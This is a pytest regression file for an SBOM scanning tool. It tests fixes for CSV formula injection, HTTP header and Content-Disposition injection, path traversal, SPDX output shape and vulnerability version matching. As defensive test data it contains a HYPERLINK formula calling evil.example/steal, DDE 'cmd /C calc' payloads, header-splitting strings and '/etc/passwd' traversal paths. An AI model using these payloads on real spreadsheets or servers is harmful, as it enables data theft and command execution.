"""Regression guards for the defects the 2026-12-11/12 QA pass fixed (each test names the finding it pins).

Hermetic and fast: nothing is read from outside the checkout, no network, no LLM. The probes that FOUND these defects live in the other
``test_qa_*`` files (their strict-xfail markers were removed as the fixes landed); this file pins the fixes from the product side - the
helper functions and the shapes they must keep.
"""
from __future__ import annotations

import csv
import http.client
import io
import itertools
import json
import os
import re
import threading
import urllib.parse
from http.server import ThreadingHTTPServer
from typing import Any, Dict, List

import pytest

from bts_sbom import ossscan
from bts_sbom._internal import osv_local_db
from bts_sbom._internal.version_cmp import compare_versions
from bts_sbom_app import binscan, compat, compat_c, cra, evals, pipeline, reimpl_c, sbom, selfcheck, srcscan, util, workspace
from bts_sbom_app import server as server_mod
from bts_sbom_app.sblo import rules as sblo_rules

PAYLOAD = '=HYPERLINK("http://evil.example/steal","click me")'
_TRIGGERS = ("=", "+", "@", "\t", "\r")


def _cells(text: str) -> List[str]:
    return [c for row in csv.reader(io.StringIO(text)) for c in row]


def _assert_no_live_formula(text: str) -> None:
    bad = [c for c in _cells(text) if c.startswith(_TRIGGERS)]
    assert not bad, "a cell would run as a spreadsheet formula: %r" % bad


# ======================================================================================= QA-SEC-02: CSV formula injection
@pytest.mark.parametrize("v", [PAYLOAD, "+1+1", "@SUM(1)", "\t=1+1", "\r=1+1", "=cmd|' /C calc'!A0", "-1+cmd|' /C calc'!A0", "-@SUM(A1)"])
def test_csv_safe_neutralises_every_formula_trigger(v):
    assert util.csv_safe(v) == "'" + v


@pytest.mark.parametrize("v", ["plain", "-1", "-2.5", "- a dash and words", "1+1", "a=b", "x@y.z", "", "ü한글"])
def test_csv_safe_leaves_ordinary_text_alone(v):
    assert util.csv_safe(v) == v


def test_csv_safe_numbers_pass_through_and_none_is_an_empty_cell():
    assert util.csv_safe(5) == 5 and util.csv_safe(-3) == -3 and util.csv_safe(2.5) == 2.5 and util.csv_safe(True) is True
    assert util.csv_safe(None) == ""


def test_every_csv_export_neutralises_text_that_comes_from_the_scanned_project():
    rec = {"name": "p", "components": [{"name": PAYLOAD, "version": PAYLOAD, "license": PAYLOAD, "license_source": PAYLOAD,
                                         "ecosystem": PAYLOAD, "files": [PAYLOAD], "vulns": 1}]}
    _assert_no_live_formula(selfcheck.to_csv(rec))
    _assert_no_live_formula(binscan.to_csv({"binaries": [{"file": PAYLOAD, "bytes": 10, "license_strings": [PAYLOAD], "copyrights": [PAYLOAD]}]}))
    _assert_no_live_formula(srcscan.to_csv({"files": [{"file": PAYLOAD, "license": PAYLOAD, "spdx": [PAYLOAD], "copyrights": [PAYLOAD]}]}))
    _assert_no_live_formula(cra._csv(["a", "b"], [[PAYLOAD, 1], ["ok", PAYLOAD]], tail=PAYLOAD))
    _assert_no_live_formula(sblo_rules.export_csv([{"id": PAYLOAD, "text": PAYLOAD, "file": PAYLOAD, "rule_folder": PAYLOAD}]))


def test_code_metrics_csv_cannot_be_split_into_extra_columns_or_rows_and_is_neutralised():
    fns = [{"name": PAYLOAD, "file": 'a,b\n"c".py', "line": 3, "complexity": 2, "halstead": {"volume": 5.5, "effort": 9}},
           {"name": "ok", "file": "x.py", "line": 1}]
    text = server_mod._code_metrics_csv(fns)
    rows = list(csv.reader(io.StringIO(text)))
    assert len(rows) == 3 and all(len(r) == len(server_mod._CODE_METRIC_COLS) for r in rows)      # header + 2 functions, 18 columns each
    assert rows[1][0] == "'" + PAYLOAD and rows[1][1] == 'a,b\n"c".py'
    _assert_no_live_formula(text)


# ======================================================================================= QA-SEC-05: response splitting
def test_a_response_header_value_can_never_carry_a_line_break():
    v = server_mod._header_safe("1.2.3.4\r\n X-Injected-By-Fold: evil\x00\x7f\tkept")
    assert "\r" not in v and "\n" not in v and "\x00" not in v and "\x7f" not in v
    assert "\t" in v and v.startswith("1.2.3.4") and v.endswith("kept")
    assert server_mod._header_safe(42) == "42"


# ======================================================================================= QA-FUZZ-04: Windows device names in archives
@pytest.mark.parametrize("name,want", [
    ("nul", "_nul"), ("NUL.txt", "_NUL.txt"), ("a/con", "a/_con"), ("a\\Aux.c", "a/_Aux.c"), ("COM1", "_COM1"), ("lpt9.log", "_lpt9.log"),
    ("nul.", "_nul."), ("conin$", "_conin$"), ("x/prn /y", "x/_prn /y"),
    ("console.txt", "console.txt"), ("nulled", "nulled"), ("connect", "connect"), ("a/b/c.txt", "a/b/c.txt"), ("com10", "com10"),
])
def test_device_safe_name_renames_only_real_dos_device_names(name, want):
    assert ossscan._device_safe_name(name) == want


# ======================================================================================= QA-SEC-01: component path containment
def test_contained_path_accepts_only_plain_relative_paths_inside_the_root(tmp_path):
    root = tmp_path / "src"
    (root / "a").mkdir(parents=True)
    (root / "a" / "b.c").write_text("x", encoding="utf-8")
    want = os.path.realpath(str(root / "a" / "b.c"))
    assert util.contained_path(str(root), "a/b.c") == want
    assert util.contained_path(str(root), "./a//b.c") == want
    assert util.contained_path(str(root), "a\\b.c") == want
    for bad in ["", "\x00", "/etc/passwd", "\\windows\\win.ini", "C:\\Windows\\win.ini", "C:/x", "//server/share/x", "..", "a/../../x", "a\\..\\..\\x"]:
        assert util.contained_path(str(root), bad) is None, bad


def test_contained_path_refuses_a_symlink_that_leaves_the_root(tmp_path):
    root, outside = tmp_path / "src", tmp_path / "outside"
    root.mkdir()
    outside.mkdir()
    (outside / "secret.txt").write_text("s", encoding="utf-8")
    try:
        os.symlink(str(outside), str(root / "link"), target_is_directory=True)
    except (OSError, NotImplementedError):
        pytest.skip("this account may not create symlinks")
    assert util.contained_path(str(root), "link/secret.txt") is None


# ======================================================================================= QA-FMT-01/03, QA-SBOM-07: SPDX shape
COMPS: List[Dict[str, Any]] = [
    {"name": "django", "version": "2.2.0", "ecosystem": "PyPI", "relationship": "direct", "license": "BSD-3-Clause", "purl": "pkg:pypi/django@2.2.0"},
    {"name": "sqlparse", "version": "0.2.4", "ecosystem": "PyPI", "relationship": "transitive", "license": "BSD-3-Clause", "purl": "pkg:pypi/sqlparse@0.2.4"},
]


def test_spdx_has_the_application_as_root_with_the_direct_dependencies_below_it():
    doc = sbom.spdx("myproj", COMPS)
    assert sbom.validate_spdx(doc) == []
    roots = [p for p in doc["packages"] if p.get("primaryPackagePurpose") == "APPLICATION"]
    assert len(roots) == 1 and roots[0]["name"] == "myproj"
    assert "empty license declaration" not in roots[0].get("comment", "")             # the application's own license is not part of this analysis
    ids = {p["name"]: p["SPDXID"] for p in doc["packages"]}
    depends = [(r["spdxElementId"], r["relatedSpdxElement"]) for r in doc["relationships"] if r["relationshipType"] == "DEPENDS_ON"]
    assert depends == [(ids["myproj"], ids["django"])]
    described = {r["relatedSpdxElement"] for r in doc["relationships"] if r["relationshipType"] == "DESCRIBES"}
    assert described == {ids["myproj"], ids["sqlparse"]}                              # roots only: django is reached through DEPENDS_ON
    assert set(doc["documentDescribes"]) == described
    assert "DROPPED" not in doc["comment"]


def test_spdx_packages_carry_their_purl_as_an_external_ref():
    doc = sbom.spdx("myproj", COMPS)
    want = {c["name"]: c["purl"] for c in COMPS}
    for p in doc["packages"]:
        if p["name"] in want:
            refs = [e for e in p["externalRefs"] if e["referenceType"] == "purl"]
            assert refs == [{"referenceCategory": "PACKAGE-MANAGER", "referenceType": "purl", "referenceLocator": want[p["name"]]}]


def test_spdx_without_direct_dependencies_adds_no_root_package():
    doc = sbom.spdx("myproj", [dict(COMPS[1])])
    assert [p["name"] for p in doc["packages"]] == ["sqlparse"] and not any(r["relationshipType"] == "DEPENDS_ON" for r in doc["relationships"])


def test_spdx_root_never_shares_a_name_with_a_component():
    """Relationships resolve by package NAME: a project called like its own dependency must not turn the edge into a self-loop."""
    doc = sbom.spdx("myproj", [dict(COMPS[0], name="myproj", purl="pkg:pypi/myproj@2.2.0")])
    assert sorted(p["name"] for p in doc["packages"]) == ["myproj", "myproj (application)"]
    depends = [r for r in doc["relationships"] if r["relationshipType"] == "DEPENDS_ON"]
    assert len(depends) == 1 and depends[0]["spdxElementId"] != depends[0]["relatedSpdxElement"]
    assert "DROPPED" not in doc["comment"]


# ======================================================================================= QA-SBOM-06: no local path in a shared SBOM
@pytest.mark.parametrize("src,want", [
    ("https://user:tok3n@github.com/o/r.git", "https://github.com/o/r.git"),
    ("git@github.com:o/r.git", "git@github.com:o/r.git"),
    ("C:\\Users\\someone\\work\\proj", "proj"),
    ("/home/someone/work/proj/", "proj"),
    ("", "local-folder"),
])
def test_public_source_never_carries_credentials_or_a_local_directory_layout(src, want):
    assert sbom._public_source(src) == want


def test_cyclonedx_lineage_property_uses_the_public_source():
    doc = sbom.cyclonedx("p", [], [], lineage={"source": "C:\\Users\\someone\\work\\proj", "commit": "abc123"})
    props = {p["name"]: p["value"] for p in doc["metadata"]["properties"]}
    assert props["bts-sbom:lineage:source"] == "proj" and props["bts-sbom:lineage:commit"] == "abc123"


# ======================================================================================= QA-SBOM-05 / QA-FMT-05: provenance
def test_lineage_commit_is_the_sources_real_head_and_the_snapshot_commit_is_reproducible(make_repo, tmp_path):
    src = make_repo({"requirements.txt": "flask==1.0\n"})
    real_head = workspace.git(src, "rev-parse", "HEAD")[1].strip()
    with open(os.path.join(src, "extra.txt"), "w", encoding="utf-8") as fh:             # uncommitted content: the work copy needs a snapshot commit to carry it
        fh.write("uncommitted\n")
    out = []
    for n in (1, 2):
        wr = str(tmp_path / ("work%d" % n))
        os.makedirs(wr)
        out.append(workspace.prepare(src, wr))
    assert all(r["ok"] for r in out), out
    a, b = out[0]["lineage"], out[1]["lineage"]
    assert a["commit"] == b["commit"] == real_head and a["uncommitted_changes_included"] is True
    assert a["snapshot_commit"] == b["snapshot_commit"] and a["snapshot_commit"] != real_head       # identical input -> identical snapshot hash


# ======================================================================================= QA-GATE-01: getattr(pkg, "name") is a use
def test_getattr_with_two_arguments_is_a_use_of_the_symbol_but_the_guarded_forms_are_not(tmp_path):
    root = tmp_path / "proj"
    root.mkdir()
    (root / "app.py").write_text('import toylib\nf = getattr(toylib, "fetch")\ngetattr(toylib, "post")(1, 2)\n'
                                 'getattr(toylib, "opt", None)\nhasattr(toylib, "probe")\n', encoding="utf-8")
    syms = compat.scan_usage(compat.ProjectIndex(str(root)), ["toylib"])["symbols"]
    assert "toylib.fetch" in syms and "toylib.post" in syms
    assert syms["toylib.post"]["calls"][0]["npos"] == 2          # the outer call's argument shape is recorded, so a signature change can be checked
    assert "toylib.opt" not in syms and "toylib.probe" not in syms


# ======================================================================================= QA-GATE-11/12: macro <-> function
def _c_compare(old_h: str, new_h: str, app: str) -> Dict[str, Any]:
    old_api, new_api = compat_c.api_model({"x.h": old_h}), compat_c.api_model({"x.h": new_h})
    return compat_c.compare(compat_c.usage_of([("app.c", app)], old_api), old_api, new_api)


def test_a_call_that_still_fits_after_a_macro_became_a_function_or_back_is_not_flagged():
    app = '#include "x.h"\nint main(void){ LOG("hi"); return 0; }\n'
    to_function = _c_compare("#define LOG(msg) ((void)(msg))\n", "void LOG(const char *msg);\n", app)
    to_macro = _c_compare("void LOG(const char *msg);\n", "#define LOG(msg) ((void)(msg))\n", app)
    for cmp in (to_function, to_macro):
        assert not [f for f in cmp["findings"] if f["rule"] == "CMP-C-CALL"], cmp["findings"]
        assert cmp["verified"] == 1


def test_a_variadic_macro_replacement_accepts_any_argument_count():
    app = '#include "x.h"\nint main(void){ LOG("a", 1, 2); return 0; }\n'
    cmp = _c_compare("void LOG(const char *fmt, int a, int b);\n", "#define LOG(...) ((void)0)\n", app)
    assert not [f for f in cmp["findings"] if f["rule"] == "CMP-C-CALL"], cmp["findings"]


# ======================================================================================= QA-GATE-22: the differential oracle's lengths
def test_the_differential_driver_samples_lengths_well_past_100_and_sizes_its_buffers_for_them():
    iface = {"module": "cz", "language": "c", "variables": [], "types": [], "functions": [{
        "name": "copy_n", "kind": "function", "variadic": False, "ret": "int",
        "params": [{"name": "out", "type": "unsigned char *", "text": "unsigned char *out", "funcptr": False},
                   {"name": "in", "type": "const unsigned char *", "text": "const unsigned char *in", "funcptr": False},
                   {"name": "len", "type": "int", "text": "int len", "funcptr": False}]}]}
    spec = reimpl_c.build_differential(iface)
    assert spec["comparable"] == ["copy_n"], spec["skipped"]
    lens = [int(m) for m in re.findall(r"len=(\d+)", spec["source"])]
    assert lens and 100 < max(lens) <= reimpl_c._MAX_LEN                      # the old pool stopped at 100: a hidden cap at 128/256/512 was never reached
    assert "ob[%d]" % reimpl_c._OB_SIZE in spec["source"] and "nb[%d]" % reimpl_c._OB_SIZE in spec["source"]
    assert "first_diff(ob, nb, %d)" % reimpl_c._OB_SIZE in spec["source"]       # the whole (enlarged) output buffer is compared
    assert reimpl_c._OB_SIZE >= 4 * reimpl_c._MAX_LEN
    assert reimpl_c._POOL_SIZE >= 300 + reimpl_c._MAX_LEN                    # input offsets reach 299; the longest sampled input must still fit in the pool


# ======================================================================================= QA-FUZZ-01: version order is transitive
def test_compare_versions_is_a_consistent_order_over_mixed_letter_suffixes():
    vs = ["1.0.2", "1.0.2a", "1.0.2b", "1.0.2alpha", "1.0.2beta", "1.0.2rc1", "1.0.2-rc1", "1.0.2final", "1.0.2-ga", "1.0.3", "1.0.1z", "1.0.2dev"]
    c = compare_versions
    for a, b, d in itertools.permutations(vs, 3):
        if c(a, b) < 0 and c(b, d) < 0:
            assert c(a, d) < 0, (a, b, d)
        if c(a, b) == 0 and c(b, d) == 0:
            assert c(a, d) == 0, (a, b, d)
    assert c("1.0.2a", "1.0.2") > 0 > c("1.0.2alpha", "1.0.2") and c("1.0.2a", "1.0.2alpha") > 0
    assert c("1.0-final", "1.0-rc1") > 0                                      # a release word is after a release candidate (lexical order said the opposite)


# ======================================================================================= QA-SEC-06: a project name outside latin-1 in a header
KOREAN = "한글프로젝트"


def _serve_project(tmp_path, name, **extra):
    """A real server over an evidence folder holding one project record called ``name`` (an explicit ``--name`` is not reduced to ASCII)."""
    folder = tmp_path / "ev" / "p1"
    folder.mkdir(parents=True)
    rec = {"schema": pipeline.PROJECT_SCHEMA, "name": name, "components": [], "vulns": [], "metrics": {}, **extra}
    (folder / "p1.json").write_text(json.dumps(rec, ensure_ascii=False), encoding="utf-8")
    st = server_mod.State(evals.repo_root(), str(tmp_path / "ev"), None)
    httpd = ThreadingHTTPServer(("127.0.0.1", 0), server_mod.make_handler(st))
    threading.Thread(target=httpd.serve_forever, daemon=True).start()
    return httpd, httpd.server_address[1]


def _get(port, path):
    conn = http.client.HTTPConnection("127.0.0.1", port, timeout=10)
    try:
        conn.request("GET", path)
        r = conn.getresponse()
        return r.status, {k.lower(): v for k, v in r.getheaders()}, r.read()
    finally:
        conn.close()


def test_a_download_named_after_a_hangul_project_is_one_well_formed_response(tmp_path):
    """Header text is latin-1 on the wire. A Hangul name raised UnicodeEncodeError inside send_header; the 500 that followed was appended to the
    still-buffered half response, so the client got ``200 text/csv`` + a stray second status line + a JSON body shorter than Content-Length."""
    httpd, port = _serve_project(tmp_path, KOREAN)
    try:
        for route, suffix in (("/api/selfcheck/", "-selfcheck.csv"),):
            status, hdr, body = _get(port, route + urllib.parse.quote(KOREAN))
            assert status == 200, (route, status, body[:200])
            assert hdr["content-type"].startswith("text/csv") and int(hdr["content-length"]) == len(body)
            cd = hdr["content-disposition"]
            assert cd.isascii() and re.fullmatch(r"attachment; filename=\"[A-Za-z0-9._ -]*\"; filename\*=UTF-8''[A-Za-z0-9._~%-]+", cd), cd
            assert urllib.parse.unquote(cd.rsplit("''", 1)[1]) == KOREAN + suffix              # a browser that reads RFC 5987 saves it under the real name
    finally:
        httpd.shutdown()


def test_the_code_metrics_download_of_a_hangul_project_is_not_corrupted_either(tmp_path):
    """The second route that names its download after the project."""
    fn = {"name": "calc", "file": "svc.py", "line": 3, "complexity": 2}
    httpd, port = _serve_project(tmp_path, KOREAN, arch={"code": {"functions": [fn]}})
    try:
        status, hdr, body = _get(port, "/api/code-metrics/" + urllib.parse.quote(KOREAN))
        assert status == 200 and int(hdr["content-length"]) == len(body) and body.decode("utf-8").startswith("name,file,line,complexity")
        assert urllib.parse.unquote(hdr["content-disposition"].rsplit("''", 1)[1]) == KOREAN + "-code-metrics.csv"
    finally:
        httpd.shutdown()


@pytest.mark.parametrize("name", ['x"; filename*=UTF-8\'\'evil.exe; a="', "a/b\\c", "tab\there", "../../etc/passwd", "", "한글", "ü-latin1", "lone\ud800surrogate"])
def test_attachment_header_is_ascii_and_a_name_cannot_add_a_parameter(name):
    cd = server_mod._attachment_header(name + "-x.csv")
    assert cd.isascii() and re.fullmatch(r"attachment; filename=\"[A-Za-z0-9._ -]+\"; filename\*=UTF-8''[A-Za-z0-9._~%-]+", cd), cd
    assert [p.strip().split("=", 1)[0] for p in cd.split(";")] == ["attachment", "filename", "filename*"]      # exactly the two parameters the helper wrote
    real = urllib.parse.unquote(cd.rsplit("''", 1)[1])
    assert "/" not in real and "\\" not in real and "\t" not in real


def test_the_ascii_fallback_of_an_all_hangul_name_is_not_a_dash_or_dot_led_file_name():
    fallback = re.match(r'attachment; filename="([^"]*)"', server_mod._attachment_header(KOREAN + "-selfcheck.csv")).group(1)
    assert fallback and fallback[0] not in "-." and fallback.endswith("selfcheck.csv")


def test_attachment_header_keeps_an_ordinary_name_readable():
    assert server_mod._attachment_header("myproj-selfcheck.csv") == 'attachment; filename="myproj-selfcheck.csv"; filename*=UTF-8\'\'myproj-selfcheck.csv'


def test_a_header_value_outside_latin1_never_aborts_the_response(tmp_path, monkeypatch):
    """The belt to the braces above: whatever route sets a header, a character the wire cannot carry degrades to '?', it does not kill the answer."""
    httpd, port = _serve_project(tmp_path, "plain")
    monkeypatch.setattr(server_mod.selfcheck, "to_csv", lambda rec: "a,b\r\n")
    monkeypatch.setattr(server_mod, "_attachment_header", lambda f: 'attachment; filename="%s"' % KOREAN)        # a future caller that forgets the helper
    try:
        status, hdr, body = _get(port, "/api/selfcheck/plain")
        assert status == 200 and body == b"a,b\r\n" and hdr["content-disposition"] == 'attachment; filename="??????"'
    finally:
        httpd.shutdown()


def test_an_error_after_the_status_line_is_answered_with_one_clean_500_not_glued_to_the_half_built_response(tmp_path, monkeypatch):
    """Whatever raises between send_response() and end_headers() (here: the header sanitiser), the buffered 200 must not prefix the 500."""
    httpd, port = _serve_project(tmp_path, "plain")
    real = server_mod._header_safe

    def boom(value):
        if str(value).startswith("attachment"):
            raise RuntimeError("boom")
        return real(value)

    monkeypatch.setattr(server_mod, "_header_safe", boom)
    try:
        status, hdr, body = _get(port, "/api/selfcheck/plain")
        assert status == 500 and hdr["content-type"].startswith("application/json")
        assert hdr["content-length"] == str(len(body)) and json.loads(body)["error"] == "internal error"
        assert "content-disposition" not in hdr
    finally:
        httpd.shutdown()


# ======================================================================================= QA-MATCH-01 (end to end): a mirror-labelled record
BITNAMI = {"id": "BIT-django-2020-7471", "affected": [{
    "package": {"name": "django", "ecosystem": "Bitnami", "purl": "pkg:bitnami/django"},
    "ranges": [{"type": "SEMVER", "events": [{"introduced": "1.11.0"}, {"fixed": "1.11.28"}, {"introduced": "2.2.0"}, {"fixed": "2.2.10"}]}]}]}


def test_a_mirror_labelled_record_is_evaluated_in_the_version_syntax_of_the_queried_package():
    """The first MATCH-01 fix only covered a record labelled ``PyPI``. The shipped snapshot stores Bitnami records ("SEMVER" ranges) under the PyPI
    package, and the offline lookup evaluated them in the record's own ecosystem: 1.11.post1 was unparsable semver -> a vulnerable version was
    missed, and epoch versions (1!1.4) were reported as affected (659-probe battery: 48 false positives + 1 false negative, all BIT-*)."""
    affects = osv_local_db._vuln_affects
    assert affects(BITNAMI, "django", "1.11.post1", "PyPI") is True              # a PEP 440 post-release inside [1.11.0, 1.11.28)
    assert affects(BITNAMI, "django", "1.11.28", "PyPI") is False                 # the fixed version
    assert affects(BITNAMI, "django", "1.10.9", "PyPI") is False                  # below the first window
    assert affects(BITNAMI, "django", "1!1.4", "PyPI") is False                   # an epoch outranks every epoch-0 window
    assert affects(BITNAMI, "django", "2.2.9", "PyPI") is True and affects(BITNAMI, "django", "2.2.10", "PyPI") is False


def test_the_queried_ecosystem_only_fills_in_where_the_record_names_no_version_syntax():
    npm = {"affected": [{"package": {"name": "left-pad", "ecosystem": "npm"},
                         "ranges": [{"type": "SEMVER", "events": [{"introduced": "1.0.0"}, {"fixed": "1.2.0"}]}]}]}
    assert osv_local_db._vuln_affects(npm, "left-pad", "1.1.0", "PyPI") is True      # the record's own (npm/semver) rules still decide
    assert osv_local_db._vuln_affects(npm, "left-pad", "1.2.0", "PyPI") is False
    assert osv_local_db._vuln_affects(npm, "left-pad", "1.1.0") is True               # the old two-argument call keeps working
